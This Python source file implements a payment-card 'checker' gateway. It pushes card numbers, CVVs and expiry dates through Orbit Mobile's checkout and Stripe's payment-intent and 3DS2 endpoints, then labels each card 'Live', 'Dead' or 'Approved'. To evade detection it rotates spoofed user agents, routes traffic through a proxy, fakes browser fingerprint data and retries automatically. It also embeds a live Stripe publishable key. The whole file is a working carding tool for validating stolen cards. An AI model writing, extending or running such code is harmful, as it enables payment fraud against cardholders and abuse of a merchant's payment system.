import requests
import urllib.parse
import json
import os
import asyncio
import random
from typing import Dict, Any
from .base import BaseGateway
from .utils import validate_card_format, get_card_info, get_country_code_from_bin

# HTTP Proxy configuration from Replit Secrets (single URL)
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
}


def get_random_proxy():
    """Return the configured proxy"""
    return PROXY_CONFIG


USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36'
]


def get_random_user_agent():
    """Get a random User-Agent from the list"""
    return random.choice(USER_AGENTS)


class StripeAuthGateway(BaseGateway):
    """
    Stripe Auth Gateway using Orbit Mobile API
    Uses Mobile Proxy
    """

    @property
    def name(self) -> str:
        return "Stripe Auth"

    @property
    def code(self) -> str:
        return "stripe_auth"

    @property
    def description(self) -> str:
        return "Stripe authentication via Orbit Mobile (Mobile Proxy)"

    def __init__(self):
        self.orbit_api_key = os.getenv('ORBIT_API_KEY')
        self.bearer_token = os.getenv('ORBIT_BEARER_TOKEN')
        self.stripe_public_key = os.getenv('STRIPE_PUBLIC_KEY',
                                           'pk_live_51PxRR2P6VkUUZQfRj1vlNqINPpOsasYi6D4wFOvqMFmhPaAN5Vm88E97UJogiJkaro9BD3jZD3stkndEAKp68qS100NEBDKNmA')
        self.plan_id = 726

        if not self.orbit_api_key or not self.bearer_token:
            raise ValueError("ORBIT_API_KEY and ORBIT_BEARER_TOKEN must be set in environment")

    async def check_card(
            self,
            card_number: str,
            exp_month: str,
            exp_year: str,
            cvv: str,
            user_id: int,
            turbo_mode: bool = False,
            retry_count: int = 0,
            max_retries: int = 3
    ) -> Dict[str, Any]:
        """
        Check card using Stripe Auth (Orbit Mobile) flow
        """
        print("\n" + "=" * 60)
        print("🚀 STRIPE AUTH GATEWAY")
        print("=" * 60)

        is_valid, validation_message = validate_card_format(card_number, exp_month, exp_year, cvv)

        if not is_valid:
            print(f"❌ VALIDATION FAILED: {validation_message}")
            card_info = get_card_info(card_number)

            # If card is expired, mark as Dead instead of Validation Failed
            status = "Dead" if validation_message == "Card expired" else "Validation Failed"
            response_msg = "Card expired ❌" if validation_message == "Card expired" else validation_message

            return {
                'status': status,
                'message': response_msg,
                'response': response_msg,
                'bin_info': card_info,
                'gateway': self.code
            }

        card_info = get_card_info(card_number)
        country_code = get_country_code_from_bin(card_number)

        print(f"🌍 Card Country: {card_info.get('country', 'Unknown')} ({country_code})")
        print(f"💳 Card Brand: {card_info.get('brand', 'Unknown')}")
        print("=" * 60)

        try:
            year_str = exp_year if len(exp_year) == 4 else f"20{exp_year}"

            payment_intent_id, client_secret = await self._create_payment_intent()

            if not payment_intent_id or not client_secret:
                return {
                    'status': 'Error',
                    'message': 'Failed to create payment intent',
                    'response': 'Failed to create payment intent',
                    'bin_info': card_info,
                    'gateway': self.code
                }

            print(f"\n✅ Payment Intent Created: {payment_intent_id}")
            print("=" * 60)

            confirm_response = await self._confirm_payment(
                payment_intent_id,
                client_secret,
                card_number,
                cvv,
                exp_month,
                year_str,
                country_code
            )

            if not confirm_response:
                return {
                    'status': 'Error',
                    'message': 'Failed to confirm payment',
                    'response': 'Failed to confirm payment',
                    'bin_info': card_info,
                    'gateway': self.code
                }

            response_str = json.dumps(confirm_response)

            if 'requires_action' in response_str or 'requires_source_action' in response_str:
                print(f"\n🔐 3DS2 Authentication Required (requires_action detected)")
                print("=" * 60)

                three_d_secure_source = None

                if 'three_d_secure_2_source' in confirm_response:
                    three_d_secure_source = confirm_response.get('three_d_secure_2_source')
                elif 'next_action' in confirm_response:
                    next_action = confirm_response.get('next_action', {})
                    if 'use_stripe_sdk' in next_action:
                        use_stripe_sdk = next_action.get('use_stripe_sdk', {})
                        three_d_secure_source = use_stripe_sdk.get('three_d_secure_2_source')
                    elif 'three_d_secure_2_source' in next_action:
                        three_d_secure_source = next_action.get('three_d_secure_2_source')

                print(f"🔍 Looking for 3DS2 source in response...")
                print(f"Response keys: {list(confirm_response.keys())}")

                if three_d_secure_source:
                    print(f"✅ Found 3DS2 source: {three_d_secure_source[:50]}...")
                    auth_response = await self._authenticate_3ds2(three_d_secure_source)

                    if auth_response:
                        state = auth_response.get('state', '')

                        status, message = self._classify_response(state, auth_response)

                        return {
                            'status': status,
                            'message': message,
                            'response': json.dumps(auth_response, indent=2),
                            'bin_info': card_info,
                            'gateway': self.code
                        }
                else:
                    print(f"⚠️ 3DS2 source not found, classifying based on confirm_response")
                    print(f"Full response: {json.dumps(confirm_response, indent=2)[:500]}...")

                status, message = self._classify_response('', confirm_response)
                print(f"📊 Classification: {status} - {message}")

                return {
                    'status': status,
                    'message': message,
                    'response': json.dumps(confirm_response, indent=2),
                    'bin_info': card_info,
                    'gateway': self.code
                }

            status, message = self._classify_response('', confirm_response)

            return {
                'status': status,
                'message': message,
                'response': json.dumps(confirm_response, indent=2),
                'bin_info': card_info,
                'gateway': self.code
            }

        except (requests.exceptions.Timeout, requests.exceptions.ConnectionError,
                requests.exceptions.RequestException) as e:
            error_type = type(e).__name__
            print(f"\n❌ {error_type}: {e}")

            print("\n" + "🔄" * 30)
            print(f"⚠️  {error_type.upper()} - Retrying card (Attempt #{retry_count + 1})...")
            print("🔄" * 30 + "\n")
            await asyncio.sleep(2)
            return await self.check_card(card_number, exp_month, exp_year, cvv, user_id, turbo_mode, retry_count + 1,
                                         max_retries)

        except Exception as e:
            print(f"\n❌ Error in Stripe Auth: {e}")
            return {
                'status': 'Error',
                'message': str(e),
                'response': str(e),
                'bin_info': card_info,
                'gateway': self.code
            }

    async def _create_payment_intent(self):
        """
        Step 1: Create payment intent via Orbit API
        Returns: (payment_intent_id, client_secret)
        """
        print("\n[Step 1] Creating Payment Intent...")
        print("=" * 60)

        url = "https://be.orbitmobile.com/payment/create/intent"

        headers = {
            'host': 'be.orbitmobile.com',
            'accept': 'application/json',
            'accept-language': 'en',
            'apikey': self.orbit_api_key,
            'app-version': '1.2',
            'authorization': f'Bearer {self.bearer_token}',
            'companycode': 'Web',
            'content-type': 'application/json',
            'operatingsystem': 'web',
            'origin': 'https://orbitmobile.com',
            'referer': 'https://orbitmobile.com/',
            'user-agent': get_random_user_agent()
        }

        data = {
            'planId': self.plan_id,
            'currency': 'usd'
        }

        try:
            loop = asyncio.get_event_loop()
            response = await loop.run_in_executor(
                None,
                lambda: requests.post(url, json=data, headers=headers, proxies=get_random_proxy(), timeout=15)
            )

            print(f"Status Code: {response.status_code}")

            if response.status_code == 200:
                response_data = response.json()
                payment_intent_id = response_data.get('paymentIntentId')
                client_secret = response_data.get('clientSecret')

                print(f"Payment Intent ID: {payment_intent_id}")
                print("✅ Payment intent created successfully")
                print("=" * 60)

                return payment_intent_id, client_secret
            else:
                print(f"❌ Failed with status {response.status_code}")
                print(f"Response: {response.text[:200]}")
                print("=" * 60)
                return None, None

        except Exception as e:
            print(f"❌ Error creating payment intent: {e}")
            print("=" * 60)
            return None, None

    async def _confirm_payment(self, payment_intent_id, client_secret, card_number, cvv, exp_month, exp_year,
                               country_code):
        """
        Step 2: Confirm payment with card details via Stripe API
        """
        print("\n[Step 2] Confirming Payment...")
        print("=" * 60)

        url = f"https://api.stripe.com/v1/payment_intents/{payment_intent_id}/confirm"

        headers = {
            'User-Agent': get_random_user_agent(),
            'Pragma': 'no-cache',
            'Accept': '*/*',
            'Content-Type': 'application/x-www-form-urlencoded'
        }

        data_dict = {
            'return_url': 'https://orbitmobile.com/process-payment',
            'payment_method_data[type]': 'card',
            'payment_method_data[card][number]': card_number,
            'payment_method_data[card][cvc]': cvv,
            'payment_method_data[card][exp_year]': exp_year,
            'payment_method_data[card][exp_month]': exp_month,
            'payment_method_data[allow_redisplay]': 'unspecified',
            'payment_method_data[billing_details][address][country]': country_code,
            'payment_method_data[payment_user_agent]': 'stripe.js/90ba9e8cd5; stripe-js-v3/90ba9e8cd5; split-card-element',
            'payment_method_data[referrer]': 'https://orbitmobile.com',
            'payment_method_data[time_on_page]': '51623',
            'expected_payment_method_type': 'card',
            'use_stripe_sdk': 'true',
            'key': self.stripe_public_key,
            'client_secret': client_secret
        }

        data = urllib.parse.urlencode(data_dict)

        print(f"Card: ****{card_number[-4:]}")
        print(f"Expiry: {exp_month}/{exp_year}")
        print(f"Country: {country_code}")

        try:
            loop = asyncio.get_event_loop()
            response = await loop.run_in_executor(
                None,
                lambda: requests.post(url, data=data, headers=headers, proxies=get_random_proxy(), timeout=15)
            )

            print(f"Status Code: {response.status_code}")

            if response.status_code == 200:
                response_data = response.json()
                print("✅ Payment confirmed")
                print("=" * 60)
                return response_data
            elif response.status_code == 402:
                try:
                    response_data = response.json()
                    error_info = response_data.get('error', {})
                    error_code = error_info.get('code', 'unknown')
                    decline_code = error_info.get('decline_code', 'unknown')
                    error_message = error_info.get('message', 'Card declined')

                    print(f"💳 Card Response: {error_code}")
                    print(f"📊 Decline Code: {decline_code}")
                    print(f"📝 Message: {error_message}")
                    print("=" * 60)
                    return response_data
                except:
                    print(f"❌ Failed with status {response.status_code}")
                    print(f"Response: {response.text[:200]}")
                    print("=" * 60)
                    return {'error': {'code': 'card_declined', 'message': 'Card declined'}}
            else:
                print(f"❌ Failed with status {response.status_code}")
                print(f"Response: {response.text[:200]}")
                print("=" * 60)
                try:
                    return response.json()
                except:
                    return {'error': {'code': 'unknown_error', 'message': response.text[:200]}}

        except Exception as e:
            print(f"❌ Error confirming payment: {e}")
            print("=" * 60)
            return {'error': {'code': 'exception', 'message': str(e)}}

    async def _authenticate_3ds2(self, three_d_secure_source):
        """
        Step 3: Authenticate with 3DS2
        """
        print("\n[Step 3] 3DS2 Authentication...")
        print("=" * 60)

        url = "https://api.stripe.com/v1/3ds2/authenticate"

        headers = {
            'User-Agent': get_random_user_agent(),
            'Pragma': 'no-cache',
            'Accept': '*/*',
            'Content-Type': 'application/x-www-form-urlencoded'
        }

        browser_info = {
            'fingerprintAttempted': False,
            'fingerprintData': None,
            'challengeWindowSize': None,
            'threeDSCompInd': 'Y',
            'browserJavaEnabled': False,
            'browserJavascriptEnabled': True,
            'browserLanguage': 'en-US',
            'browserColorDepth': '24',
            'browserScreenHeight': '1440',
            'browserScreenWidth': '2560',
            'browserTZ': '-180',
            'browserUserAgent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36'
        }

        data_dict = {
            'source': three_d_secure_source,
            'browser': json.dumps(browser_info),
            'key': self.stripe_public_key
        }

        data = urllib.parse.urlencode(data_dict)

        try:
            loop = asyncio.get_event_loop()
            response = await loop.run_in_executor(
                None,
                lambda: requests.post(url, data=data, headers=headers, proxies=get_random_proxy(), timeout=15)
            )

            print(f"Status Code: {response.status_code}")

            if response.status_code == 200:
                response_data = response.json()
                state = response_data.get('state', '')
                print(f"State: {state}")
                print("✅ 3DS2 authentication completed")
                print("=" * 60)
                return response_data
            else:
                print(f"❌ Failed with status {response.status_code}")
                try:
                    error_response = response.json()
                    print(f"Response: {json.dumps(error_response, indent=2)}")
                    print("=" * 60)

                    # Return error response with special marker for 3DS2 errors
                    return {
                        'error': error_response.get('error', {}),
                        'state': '3ds2_error',
                        'status_code': response.status_code
                    }
                except:
                    print(f"Response: {response.text[:200]}")
                    print("=" * 60)
                    return None

        except Exception as e:
            print(f"❌ Error in 3DS2 authentication: {e}")
            print("=" * 60)
            return None

    def _classify_response(self, state, response_data):
        """
        Classify the response based on FATHIAZZAM KEYCHECK
        Returns: (status, message)
        """
        response_text = json.dumps(response_data)

        print("\n#FATHIAZZAM KEYCHECK")
        print("=" * 60)
        print(f"State: {state}")

        if 'succeeded' in response_text or state == 'succeeded':
            print("✅ KEYCHAIN Custom 'Charge' - succeeded found")
            return 'Approved', 'Auth succeeded'

        if 'Your card has insufficient funds.' in response_text:
            print("✅ KEYCHAIN Custom 'CUSTOM' - Insufficient Funds")
            return 'Live', 'Your card has insufficient funds.'

        # Check 3D Secure 2 not supported BEFORE requires_action (higher priority)
        if '3D Secure 2 is not supported' in response_text or 'three_d_secure_2_not_supported' in response_text or 'does not support 3D Secure' in response_text:
            print("✅ KEYCHAIN Custom 'CUSTOM' - 3D Secure 2 not supported")
            return 'Live', '3D Secure 2 is not supported for the specific transaction.'

        if 'requires_action' in response_text or 'requires_source_action' in response_text:
            print("✅ KEYCHAIN Success - requires_action found")
            return 'Live', 'Auth requires action'

        if state == 'attempted':
            print("✅ KEYCHAIN Success - attempted found (3DS2 Authentication Attempted)")
            return 'Live', 'Auth attempted'

        if state == 'challenge_required':
            print("✅ KEYCHAIN Success - challenge_required found (3DS2 Challenge Required)")
            return 'Live', 'Auth challenge required'

        has_succeeded = ('succeeded' in response_text) or (state == 'succeeded')
        has_requires_action = 'requires_action' in response_text
        has_insufficient_funds = 'Your card has insufficient funds.' in response_text
        has_requires_source_action = 'requires_source_action' in response_text
        has_attempted = state == 'attempted'
        has_challenge_required = state == 'challenge_required'

        if not (
                has_succeeded or has_requires_action or has_insufficient_funds or has_requires_source_action or has_attempted or has_challenge_required):
            print("❌ KEYCHAIN Failure - No success indicators found")

            error_info = response_data.get('error', {})
            if error_info:
                error_code = error_info.get('code', '')
                decline_code = error_info.get('decline_code', '')
                error_message = error_info.get('message', '')

                if decline_code == 'insufficient_funds':
                    return 'Live', 'Card Live - Insufficient Funds'
                elif decline_code == 'incorrect_cvc':
                    return 'Live', 'Card Live - Incorrect CVV'
                elif error_code == 'incorrect_cvc':
                    return 'Live', 'Card Live - Incorrect CVV'
                else:
                    return 'Dead', f'Card Declined - {error_message or decline_code or error_code}'

            return 'Dead', 'Card Declined'

        print("⚠️ KEYCHECK - Unhandled response")
        return 'Declined', 'Unknown Response'
